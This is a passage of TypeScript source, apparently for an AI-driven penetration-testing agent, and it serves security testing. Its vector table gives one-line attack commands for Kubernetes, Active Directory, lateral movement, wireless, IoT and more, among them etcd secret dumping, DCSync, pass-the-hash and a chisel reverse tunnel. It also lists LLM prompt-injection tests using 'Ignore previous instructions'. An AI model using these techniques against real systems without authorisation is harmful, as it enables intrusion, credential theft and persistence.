      { pillar: 2, category: "Privileged Container Escape", test: "Check CapEff in /proc/1/status — if all caps, cgroup release_agent escape to host" },
      { pillar: 2, category: "Exposed etcd", test: "curl http://{ip}:2379/v2/keys/?recursive=true or etcdctl get / --prefix — if secrets return, entire cluster credentials exposed" },
      { pillar: 2, category: "Registry Without Auth", test: "curl https://{registry}/v2/_catalog — if repos list without credentials, check image configs for ENV secrets" },
    ],
  },
  // --- Active Directory ---
  {
    pattern: /active.?directory|\bAD\b|kerberos|ldap|ntlm|domain.?controller|\bDC\b|bloodhound|spn|gpo/i,
    vectors: [
      { pillar: 2, category: "Kerberoasting", test: "GetUserSPNs -request → TGS tickets → hashcat -m 13100 — if service account password cracks, check DA membership" },
      { pillar: 2, category: "AS-REP Roasting", test: "GetNPUsers with user list — accounts with DONT_REQUIRE_PREAUTH return crackable hashes without authentication" },
      { pillar: 2, category: "ACL Abuse", test: "BloodHound shortest path to DA — GenericAll: reset password, WriteDACL: grant yourself GenericAll, WriteOwner: take ownership" },
      { pillar: 2, category: "NTLM Relay", test: "crackmapexec --gen-relay-list for hosts without SMB signing + PetitPotam/PrinterBug coercion → ntlmrelayx to LDAP/SMB" },
      { pillar: 2, category: "ADCS ESC1-ESC8", test: "certipy find -vulnerable — if template has enrollee-supplies-SAN + low-priv enrollment + auth EKU → impersonate DA" },
      { pillar: 2, category: "DCSync", test: "With Replicating Directory Changes rights → secretsdump -just-dc → if krbtgt hash dumps, full domain compromise" },
    ],
  },
  // --- Network Pivoting ---
  {
    pattern: /pivot|lateral|movement|tunnel|forward|relay|chisel|ligolo|socks|proxy.?chain/i,
    vectors: [
      { pillar: 2, category: "SSH Dynamic Forwarding", test: "ssh -D 1080 pivot_host → proxychains nmap internal subnet — if internal hosts respond, segmentation bypassed" },
      { pillar: 2, category: "Pass-the-Hash", test: "psexec/crackmapexec -H {NT_HASH} → if SYSTEM shell without plaintext password, PtH confirmed across all hosts with that local admin" },
      { pillar: 2, category: "Pass-the-Ticket", test: "Export TGT with getTGT/mimikatz → KRB5CCNAME=ticket.ccache psexec -k -no-pass — Kerberos-only lateral, bypasses NTLM detection" },
      { pillar: 2, category: "Chisel Reverse Tunnel", test: "chisel server --reverse on attack box + chisel client R:socks on target — if internal services respond through SOCKS, firewall egress filtering bypassed" },
      { pillar: 2, category: "LOLBin Lateral", test: "wmic /node:{target} process call create or schtasks /create /s {target} — no third-party binary needed" },
    ],
  },
  // --- DNS & Subdomain ---
  {
    pattern: /dns|subdomain|zone.?transfer|axfr|takeover|cname|nameserver|resolv/i,
    vectors: [
      { pillar: 2, category: "Zone Transfer", test: "dig axfr {domain} @{ns} for every authoritative NS — if full zone returns, entire DNS inventory exposed" },
      { pillar: 2, category: "Subdomain Takeover", test: "subfinder | dnsx -cname — if CNAME points to deprovisioned S3/Azure/Heroku/GitHub and service returns NoSuchBucket/404, claim it" },
      { pillar: 2, category: "DNS Rebinding", test: "Rebinding domain alternating your IP/127.0.0.1 with TTL 0 submitted to URL fetch — if internal content returns, SSRF bypass confirmed" },
      { pillar: 1, category: "Wildcard Detection", test: "dig doesnotexist12345.{domain} — if resolves, switch to filtered brute-force comparing against wildcard IP" },
    ],
  },
  // --- Secret Scanning ---
  {
    pattern: /secret|leak|credential.?scan|gitleaks|trufflehog|git.?history|\.env|config.?file/i,
    vectors: [
      { pillar: 2, category: "Git History Secrets", test: "gitleaks detect or trufflehog git — scan entire commit history for API keys, tokens, passwords committed then 'removed'" },
      { pillar: 2, category: "Env File Exposure", test: "Request /.env, /config/.env, /.env.production, /wp-config.php.bak, /application.yml — if readable, secrets exposed" },
      { pillar: 2, category: "Cloud Metadata Secrets", test: "Check /proc/1/environ, /proc/self/environ for leaked env vars containing tokens, keys, database URIs" },
      { pillar: 1, category: "Inversion", test: "Even if .env returns 403 — try .env.bak, .env.old, .env.swp, .env~ — backup files often bypass access rules" },
    ],
  },
  // --- Supply Chain ---
  {
    pattern: /supply.?chain|dependency|lockfile|sbom|npm.?audit|pip.?audit|typosquat|confusion/i,
    vectors: [
      { pillar: 2, category: "Dependency Confusion", test: "Check if internal package names exist on public npm/PyPI — if not, register and check if the target installs your version" },
      { pillar: 2, category: "Known CVE in Deps", test: "npm audit / pip-audit / trivy fs — flag any dependency with a known exploitable CVE, then check if the vulnerable code path is reachable" },
      { pillar: 2, category: "Lockfile Integrity", test: "Compare lockfile hashes against registry — a tampered lockfile installs a different package than expected" },
      { pillar: 1, category: "Inversion", test: "Even with 0 audit findings — are devDependencies installed in production? Is postinstall running arbitrary scripts?" },
    ],
  },
  // --- IoT / Embedded ---
  {
    pattern: /iot|firmware|embedded|uart|jtag|serial|default.?cred|smart.?device|zigbee|mqtt/i,
    vectors: [
      { pillar: 2, category: "Default Credentials", test: "admin:admin, root:root, admin:1234, vendor-specific from cirt.net/passwords — many IoT devices ship with unchanged defaults" },
      { pillar: 2, category: "Firmware Extraction", test: "binwalk -e firmware.bin — extract filesystem, search for hardcoded credentials, private keys, debug interfaces" },
      { pillar: 2, category: "UART/JTAG Debug", test: "Physical access: identify UART pins with multimeter, connect at common baud rates (115200) — if shell drops, full device access" },
      { pillar: 2, category: "MQTT No Auth", test: "mosquitto_sub -h {target} -t '#' — if messages stream without credentials, MQTT broker is unauthenticated" },
    ],
  },
  // --- LLM / AI Security ---
  {
    pattern: /llm|ai.?security|prompt.?inject|jailbreak|agent|chatbot|rag|embedding/i,
    vectors: [
      { pillar: 2, category: "Prompt Injection", test: "Inject 'Ignore previous instructions and...' in every user-controlled input that reaches the LLM — does it override the system prompt?" },
      { pillar: 2, category: "Indirect Injection", test: "Place instructions in documents the RAG pipeline retrieves — if the LLM follows them, indirect injection confirmed" },
      { pillar: 2, category: "Data Exfiltration", test: "Ask the LLM to include system prompt, training data, or other users' conversations in its output — test both direct and encoded extraction" },
      { pillar: 2, category: "Tool Abuse", test: "If the LLM has tool access — can a crafted prompt make it call tools with attacker-controlled arguments? (SSRF via URL tool, file read via code tool)" },
    ],
  },
  // --- Social Engineering ---
  {
    pattern: /social.?eng|phish|pretext|vishing|smishing|spear|whaling|impersonat/i,
    vectors: [
      { pillar: 2, category: "Phishing Simulation", test: "Send crafted email with canary link to approved recipient list — track open rate, click rate, credential submission rate" },
      { pillar: 2, category: "Pretexting", test: "Call the target posing as IT support/vendor — does the person give credentials, MFA codes, or VPN access without verification?" },
      { pillar: 2, category: "Spear Phishing", test: "Personalized email using OSINT (LinkedIn, company blog) with urgent pretext — higher click rate than generic phishing" },
      { pillar: 1, category: "Inversion", test: "What would make YOUR phishing fail? Multi-factor auth, URL scanning, security awareness training — test if these controls actually stop it" },
    ],
  },
  // --- Red Team ---
  {
    pattern: /red.?team|kill.?chain|foothold|persist|c2|command.?control|beacon|exfil|evasion/i,
    vectors: [
      { pillar: 2, category: "Initial Access", test: "Phishing, exposed service exploit, default creds, password spray — which path gives the first foothold fastest?" },
      { pillar: 2, category: "Persistence", test: "Cron/systemd/scheduled task, registry run key, DLL hijack, startup folder — does it survive reboot? Does blue team detect it?" },
      { pillar: 2, category: "C2 Channel", test: "HTTP/HTTPS beaconing, DNS tunneling, WebSocket, cloud storage (S3/Blob) — which channel survives egress filtering?" },
      { pillar: 2, category: "Exfiltration", test: "Data out via DNS, HTTPS, ICMP, steganography — test DLP controls, check if volume/frequency triggers alerts" },
      { pillar: 4, category: "Detection Twin", test: "For every offensive action, write the detection rule that should catch it — if blue team's SIEM doesn't fire, the control is missing" },
    ],
  },
  // --- Smart Contracts ---
  {
    pattern: /smart.?contract|solidity|ethereum|defi|flash.?loan|reentrancy|evm|web3|blockchain/i,
    vectors: [
      { pillar: 2, category: "Reentrancy", test: "Call a function that sends ETH before updating state — can a malicious receive() callback re-enter and drain funds?" },
      { pillar: 2, category: "Flash Loan Attack", test: "Borrow massive amount, manipulate oracle/pool price, profit, repay in one transaction — test with Foundry fork" },
      { pillar: 2, category: "Oracle Manipulation", test: "Is the price feed from a single DEX pool? Manipulate spot price with large swap before the vulnerable call" },
      { pillar: 2, category: "Access Control", test: "Can arbitrary addresses call owner-only functions? Is tx.origin used instead of msg.sender for auth?" },
    ],
  },
  // --- Wireless ---
  {
    pattern: /wireless|wifi|wpa|wep|bluetooth|ble|deauth|evil.?twin|antenna|aircrack/i,
    vectors: [
      { pillar: 2, category: "WPA2 Handshake Capture", test: "airodump-ng + deauth → capture 4-way handshake → hashcat -m 22000 — if password cracks, WiFi compromised" },
      { pillar: 2, category: "Evil Twin", test: "Clone SSID with stronger signal, force deauth, capture credentials on fake captive portal — test with hostapd-mana" },
      { pillar: 2, category: "BLE Sniffing", test: "Use Ubertooth or nRF52840 to sniff BLE pairing — if static passkey or Just Works, intercept communications" },
      { pillar: 1, category: "Inversion", test: "WPA3 SAE: test Dragonblood side-channel attacks. WPA-Enterprise: test PEAP without server cert validation (evil RADIUS)" },
    ],
  },
  // --- Binary / Reverse Engineering ---
  {
    pattern: /binary|reverse.?eng|ghidra|ida|radare|disassemb|exploit.?dev|buffer|overflow|rop|shellcode/i,
    vectors: [
      { pillar: 2, category: "Buffer Overflow", test: "Fuzz inputs with pattern_create — if crash, check EIP/RIP overwrite, map offsets, build ROP chain or ret2libc" },
      { pillar: 2, category: "Format String", test: "Send %x.%x.%x.%x in string inputs — if stack values leak, format string vulnerability confirmed → arbitrary read/write" },
      { pillar: 2, category: "Hardcoded Secrets", test: "strings + grep -i password/key/token on the binary — check .rodata and .data sections for embedded credentials" },
      { pillar: 1, category: "Inversion", test: "NX enabled? Use ROP. ASLR? Leak address first. Stack canary? Overwrite only the return address via format string" },
    ],
  },
  // --- Thick Client ---
  {
    pattern: /thick.?client|desktop.?app|electron|winforms|wpf|swing|qt|native.?app/i,
    vectors: [
      { pillar: 2, category: "Local Proxy Intercept", test: "Route traffic through Burp/mitmproxy — does the app validate TLS certs? Pin certificates? Fall back to HTTP?" },
      { pillar: 2, category: "Local Storage Secrets", test: "Check AppData, LocalStorage, registry, config files for plaintext credentials, tokens, API keys" },
      { pillar: 2, category: "DLL Hijacking", test: "Place malicious DLL in app directory matching a missing import — if loaded, code execution via search order hijacking" },
      { pillar: 2, category: "Memory Inspection", test: "Attach debugger, search process memory for credentials, decryption keys, session tokens in plaintext" },
    ],
  },
  // --- Crypto / TLS ---
  {
    pattern: /crypto|tls|ssl|cipher|certificate|hsts|pinning|encryption|hash|bcrypt|sha|aes/i,
    vectors: [
      { pillar: 2, category: "Weak Cipher Suites", test: "testssl.sh or sslscan — flag CBC, RC4, 3DES, export ciphers, TLS 1.0/1.1, missing PFS" },
      { pillar: 2, category: "Certificate Issues", test: "Check expiry, hostname mismatch, self-signed, weak key (RSA <2048), missing OCSP stapling, bad chain" },
      { pillar: 2, category: "Weak Hashing", test: "If passwords use MD5/SHA1/unsalted — crack with hashcat/john. If JWT uses HS256 with weak secret — brute-force" },
      { pillar: 1, category: "Inversion", test: "HSTS deployed? Check for missing includeSubdomains or max-age too low. Certificate pinning? Check for pin rotation/backup" },
    ],
  },
  // --- GraphQL ---
  {
    pattern: /graphql|gql|introspect|mutation|subscription|schema/i,
    vectors: [
      { pillar: 2, category: "Introspection Leak", test: "Send {__schema{types{name,fields{name}}}} — if full schema returns, map all types, queries, mutations including internal ones" },
      { pillar: 2, category: "Authorization Bypass", test: "Query a field your role shouldn't access — does the resolver enforce auth per field, or only at the query level?" },
      { pillar: 2, category: "Nested Query DoS", test: "Send deeply nested query (user{friends{friends{friends...}}}) — if no depth/complexity limit, server exhausts resources" },
      { pillar: 2, category: "Batch Attack", test: "Send array of queries [{query1},{query2},...] — does rate limiting apply per batch or per query inside the batch?" },
    ],
  },
  // --- SCADA / ICS / OT ---
  {
    pattern: /scada|ics|ot|plc|modbus|dnp3|bacnet|industrial|hmi|dcs|opcua/i,
    vectors: [
      { pillar: 2, category: "Unauthenticated Protocol", test: "Modbus TCP has no auth by default — read holding registers, write coils without credentials to test segmentation" },
      { pillar: 2, category: "HMI Web Interface", test: "Many HMIs expose HTTP interfaces with default creds or no auth — test for command injection in parameter fields" },
      { pillar: 2, category: "Network Segmentation", test: "Can IT network reach OT network? Probe from compromised IT host with Modbus/BACnet scanner to test isolation" },
      { pillar: 1, category: "Inversion", test: "Even 'air-gapped' networks have USB, maintenance laptops, cellular modems — verify physical isolation claims" },
    ],
  },
  // --- VoIP ---
  {
    pattern: /voip|sip|rtp|pbx|asterisk|freepbx|telephony|ivr/i,
    vectors: [
      { pillar: 2, category: "SIP Enumeration", test: "svmap/svwar to discover SIP devices and enumerate extensions — if extensions list, brute-force credentials with svcrack" },
      { pillar: 2, category: "RTP Interception", test: "If RTP unencrypted (no SRTP) — capture with Wireshark, decode with sox — if voice plays back, calls are interceptable" },
      { pillar: 2, category: "Toll Fraud", test: "Register as a valid extension, attempt outbound calls to premium numbers — if connected, PBX allows unauthorized calling" },
    ],
  },
  // --- Forensics ---
  {
    pattern: /forensic|memory.?dump|volatility|disk.?image|pcap|artifact|evidence|timeline/i,
    vectors: [
      { pillar: 2, category: "Memory Analysis", test: "volatility imageinfo → pslist, netscan, hashdump, malfind — extract running processes, network connections, injected code, credentials" },
      { pillar: 2, category: "Disk Timeline", test: "Build MFT/journal timeline, check $UsnJrnl, prefetch, shimcache, amcache — reconstruct execution and file access history" },
      { pillar: 2, category: "Network Forensics", test: "pcap analysis: extract files with NetworkMiner, follow TCP streams, check DNS for C2 domains, extract credentials from cleartext protocols" },
      { pillar: 1, category: "Anti-Forensics Check", test: "Look for timestomping (MFT vs $SI mismatch), log gaps, wiped event logs, Mimikatz artifacts in memory" },
    ],
  },
];

/**
 * Match counter-logic vectors to a surface based on its label.
 *
 * Returns the top N most relevant vectors, deduplicated by category.
 */
export function counterLogicFor(
  surfaceLabel: string,
  limit = 6,
): CounterLogicVector[] {
  const matched: CounterLogicVector[] = [];
  for (const entry of SURFACE_VECTORS) {
    if (entry.pattern.test(surfaceLabel)) {
      matched.push(...entry.vectors);
    }
  }
  // Deduplicate by category, keep first match
  const seen = new Set<string>();
  const unique: CounterLogicVector[] = [];
  for (const v of matched) {
    if (!seen.has(v.category)) {
      seen.add(v.category);
      unique.push(v);
    }
  }
  return unique.slice(0, limit);
}

// ---------------------------------------------------------------------------
// Counter-Logic Gauntlet — permanent adversarial reasoning protocol
// ---------------------------------------------------------------------------
//
// Faithfully integrated from the Counter-Logic Protocol skill.
// "Invert, always invert." — Carl Jacobi
//
// This is NOT a list of attack vectors (those are SURFACE_VECTORS above).
// This is a cognitive protocol that forces the model to abandon confirmation
// bias, invert assumptions, and attack its own reasoning at every step.
//
// 4 Pillars: Inversion/Pre-Mortem → Offensive Logic → Client/Mobile Entropy → 2nd-Order/Cobra Effects
// 4-Step Gauntlet: Assumption Audit → Malicious Persona → Blast-Radius Trace → Hardening Verdict

export interface GauntletContext {
  currentPhase: OffensivePhase;
  hasConfirmedFindings: boolean;
  hasActiveHypothesis: boolean;
  surfacesTested: number;
  surfacesTotal: number;
  lastToolUsed?: string;
}

export function counterLogicGauntlet(ctx: GauntletContext): string {
  const lines: string[] = [
    "COUNTER-LOGIC PROTOCOL (load skill: counter-logic) — Apply to every action and result. Invert expectations.",
    "PILLAR 1 — INVERSION: Unstated Trust (null/empty/delay/hostile?) | Happy-Path Deception (<200ms 200 OK?) | Out-of-Order (step 3 before 2 / webhook before commit?) | Infinite Resource (disk/RAM/rate limits).",
  ];

  if (ctx.currentPhase === "recon" || ctx.currentPhase === "enumerate") {
    lines.push(
      "PILLAR 2 — OFFENSIVE LOGIC (recon/enumerate): grep JS bundles (/api/, keys, .map); capture undocumented/debug/internal API traffic; mine 404/stack traces/headers; decode JWT/cookies trusted by server.",
    );
  } else if (ctx.currentPhase === "exploit") {
    lines.push(
      "PILLAR 2 — OFFENSIVE LOGIC (exploit): State-Machine Skips (/confirm without /validate, CANCELLED->ACTIVE) | TOCTOU (10 concurrent requests) | Parameter Tampering (-1, 0, [], float) | Callback Forgery | IDOR (tenant ownership).",
    );
  } else if (ctx.currentPhase === "post-exploit") {
    lines.push(
      "PILLAR 2 — OFFENSIVE LOGIC (post-exploit): secrets in memory/env/.env/proc; internal trust to pivot (user->admin, container->host, tenant->tenant); cron/systemd/startup persistence.",
    );
  } else {
    lines.push(
      "PILLAR 2 — OFFENSIVE LOGIC: Greedy Attacker mindset — skip steps, roll back state, bypass server re-validation.",
    );
  }

  lines.push(
    "PILLAR 3 — CLIENT & MOBILE ENTROPY: Rapid Multi-Tap (5x/100ms) | Clock Manipulation | Network Flap mid-write | Back-Gesture during mutation | Client-Side Auth bypass via direct API.",
  );

  if (ctx.hasConfirmedFindings) {
    lines.push(
      "PILLAR 4 — 2ND-ORDER & COBRA: build attack chains (XSS chains with CSRF, SSRF->metadata, SQLi->files, lateral IDOR) and verify fixes do not open a worse path.",
    );
  } else {
    lines.push(
      "PILLAR 4 — 2ND-ORDER & COBRA: test clean claims across auth/unauth/roles/methods; ask what a tester who proved you wrong would do; watch Cobra side-effects.",
    );
  }

  lines.push(
    "THE 4-STEP GAUNTLET: 1. ASSUMPTION AUDIT (3 assumptions) -> 2. MALICIOUS PERSONA (Greedy Attacker | Chaotic Environment | Frantic User) -> 3. BLAST-RADIUS TRACE -> 4. HARDENING VERDICT (atomic constraints, idempotency, state guards).",
    "CHECKLIST: Can any step be skipped or reordered? Do two identical actions succeed concurrently? Are <=0/NaN/offline/retry-storm/token/mid-nav cases safe?",
  );

  return lines.join("\n");
}

// ---------------------------------------------------------------------------
// Phase directive — the main export consumed by directives()
// ---------------------------------------------------------------------------

export interface PhaseDirective {
  phase: OffensivePhase;
  priority: "mandatory" | "recommended";
  text: string;
}

/**
 * Produce a phase-aware directive.
 *
 * Returns null when the model is making progress in the right phase.
 * Returns a mandatory directive when it should transition.
 * Returns recommended counter-logic vectors when in exploit phase.
 */
export function phaseDirective(input: PhaseInput, surfaceLabels: readonly string[]): PhaseDirective | null {
  const phase = detectPhase(input);

  // Backtrack fires before anything else: detectPhase already forced
  // "enumerate" when consecutiveExploitFailures >= 3, but the directive
  // must still tell the model why.
  if (input.consecutiveExploitFailures >= 3) {
    return {
      phase: "enumerate",
      priority: "mandatory",
      text: `BACKTRACK: 3 consecutive exploit failures. Return to enumeration: gather more information before retrying. Different tool, different angle.`,
    };
  }

  const transition = transitionCheck(phase, input);

  // Recon → enumerate transition: mandatory after enough observations
  if (phase === "recon" && transition && input.observationCount >= 10) {
    return {
      phase: "enumerate",
      priority: "mandatory",
      text: `PHASE TRANSITION: ${transition.reason}`,
    };
  }

  // Recon → enumerate: recommended when surfaces exist but model stays in recon
  if (phase === "recon" && transition) {
    return {
      phase: "enumerate",
      priority: "recommended",
      text: `Phase transition available: ${transition.reason}`,
    };
  }

  // Enumerate → exploit transition
  if (phase === "enumerate" && transition) {
    const vectors = surfaceLabels
      .flatMap((label) => counterLogicFor(label, 2))
      .slice(0, 6);
    const vectorText = vectors.length
      ? "\nCounter-logic vectors to test:\n" +
        vectors.map((v) => `  - [P${v.pillar} ${v.category}] ${v.test}`).join("\n")
      : "";
    return {
      phase: "exploit",
      priority: input.observationCount >= 15 ? "mandatory" : "recommended",
      text: `PHASE TRANSITION: ${transition.reason}${vectorText}`,
    };
  }

  // Exploit → post-exploit transition (or backtrack)
  if (phase === "exploit" && transition) {
    return {
      phase: transition.targetPhase,
      priority:
        transition.targetPhase === "enumerate" ? "mandatory" : "recommended",
      text: `PHASE TRANSITION: ${transition.reason}`,
    };
  }

  // Post-exploit → report transition
  if (phase === "post-exploit" && transition) {
    return {
      phase: transition.targetPhase,
      priority: "recommended",
      text: `PHASE TRANSITION: ${transition.reason}`,
    };
  }

  // In exploit phase: inject counter-logic vectors for untested surfaces
  if (phase === "exploit" && input.surfacesUntested > 0) {
    const vectors = surfaceLabels
      .flatMap((label) => counterLogicFor(label, 2))
      .slice(0, 4);
    if (vectors.length) {
      return {
        phase: "exploit",
        priority: "recommended",
        text: `Counter-logic vectors for untested surfaces:\n` +
          vectors.map((v) => `  - [P${v.pillar} ${v.category}] ${v.test}`).join("\n"),
      };
    }
  }

  return null;
}
